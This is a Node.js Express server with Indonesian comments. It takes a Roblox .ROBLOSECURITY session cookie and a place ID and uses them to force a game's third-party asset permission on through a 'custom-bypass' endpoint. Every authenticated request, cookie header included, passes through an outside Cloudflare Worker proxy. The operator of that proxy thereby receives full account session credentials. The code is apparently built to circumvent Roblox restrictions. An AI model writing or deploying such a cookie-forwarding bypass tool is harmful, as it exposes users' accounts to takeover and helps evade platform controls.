const express = require('express');
const axios = require('axios');
const path = require('path');
const app = express();

app.use(express.json());
app.use(express.static(path.join(__dirname, 'public')));

// ==========================================
// URL CLOUDFLARE WORKER LU (UDAH GUE MASUKIN)
// ==========================================
const CLOUDFLARE_PROXY = "https://http.rasakihydroganic.workers.dev/?url=";

// ==========================================
// ENDPOINT /debug (Cek Status via Cloudflare)
// ==========================================
app.get('/debug', async (req, res) => {
    const { cookie, placeId } = req.query;

    if (!cookie || !placeId) {
        return res.status(400).json({ error: 'Isi URL dengan format: /debug?cookie=XXX&placeId=YYY' });
    }

    try {
        const headers = {
            'Cookie': `.ROBLOSECURITY=${cookie}`,
            'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/122.0.0.0 Safari/537.36'
        };

        // 1. Ambil Universe ID via Proxy
        const uniUrl = `${CLOUDFLARE_PROXY}https://apis.roblox.com/universes/v1/places/${placeId}/universe`;
        const uniRes = await axios.get(uniUrl);
        const universeId = uniRes.data.universeId;

        // 2. Cek Config via Proxy
        const configUrl = `${CLOUDFLARE_PROXY}https://develop.roblox.com/v2/universes/${universeId}/configuration`;
        const response = await axios.get(configUrl, { headers });

        const data = response.data;
        const isAktif = data.permissions?.IsThirdPartyAssetAllowed || data.IsThirdPartyAssetAllowed;

        res.json({
            status_debug: "=== HASIL DEBUG VIA CLOUDFLARE PROXY ===",
            universe_id: universeId,
            status_di_roblox: isAktif ? "✅ BENERAN NYALA (True)" : "❌ MASIH MATI (False)",
            data_mentah: data
        });

    } catch (error) {
        res.status(500).json({ 
            error: 'Gagal ngecek via Proxy. Mungkin URL Cloudflare salah atau Proxy-nya mati.', 
            detail_error: error.response?.data || error.message 
        });
    }
});

// ==========================================
// ENDPOINT /api/custom-bypass (Tembak via Cloudflare)
// ==========================================
app.post('/api/custom-bypass', async (req, res) => {
    const { cookie, placeId } = req.body;

    if (!cookie || !placeId) {
        return res.status(400).json({ success: false, message: 'Cookie dan Place ID wajib diisi.' });
    }

    try {
        const headers = {
            'Cookie': `.ROBLOSECURITY=${cookie}`,
            'Content-Type': 'application/json',
            'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/122.0.0.0 Safari/537.36'
        };

        // 1. Dapetin Universe ID via Proxy
        const uniUrl = `${CLOUDFLARE_PROXY}https://apis.roblox.com/universes/v1/places/${placeId}/universe`;
        const uniRes = await axios.get(uniUrl);
        const universeId = uniRes.data.universeId;

        const targetUrl = `${CLOUDFLARE_PROXY}https://develop.roblox.com/v2/universes/${universeId}/configuration`;
        const payload = { permissions: { IsThirdPartyAssetAllowed: true } };

        let logs = [];

        // 2. Pancing Token via Proxy
        let csrfToken = "";
        try {
            const probe = await axios.patch(targetUrl, payload, { headers, validateStatus: (s) => s === 403 || s === 200 });
            if (probe.headers['x-csrf-token']) {
                csrfToken = probe.headers['x-csrf-token'];
                headers['X-CSRF-TOKEN'] = csrfToken;
                logs.push(`[✓] Token didapat.`);
            }
        } catch (e) {
            logs.push(`[!] Gagal pancing token: ${e.message}`);
        }

        // 3. Tembak PATCH via Proxy
        const response = await axios.patch(targetUrl, payload, { headers, validateStatus: (s) => s < 500 });

        if (response.status === 200) {
            logs.push(`[✓] PATCH 200 OK via Proxy.`);
            
            // 4. Cek Status
            const cek = await axios.get(targetUrl, { headers });
            const isAktif = cek.data.permissions?.IsThirdPartyAssetAllowed || cek.data.IsThirdPartyAssetAllowed;
            
            if (isAktif) {
                return res.json({ success: true, message: `🔥 NYALA (True)`, statusSekarang: "✅ NYALA (True)", logs });
            } else {
                return res.status(400).json({ success: false, message: `200 OK tapi False (PHP Roblox).`, statusSekarang: "❌ MATI (False)", logs });
            }
        } else {
            return res.status(400).json({ success: false, message: `Gagal. Status: ${response.status}`, statusSekarang: "❌ MATI (False)", logs });
        }

    } catch (error) {
        res.status(500).json({ success: false, message: 'Sistem Error.', details: error.message });
    }
});

const PORT = process.env.PORT || 8080;
app.listen(PORT, () => console.log(`Server berjalan di port ${PORT}`));
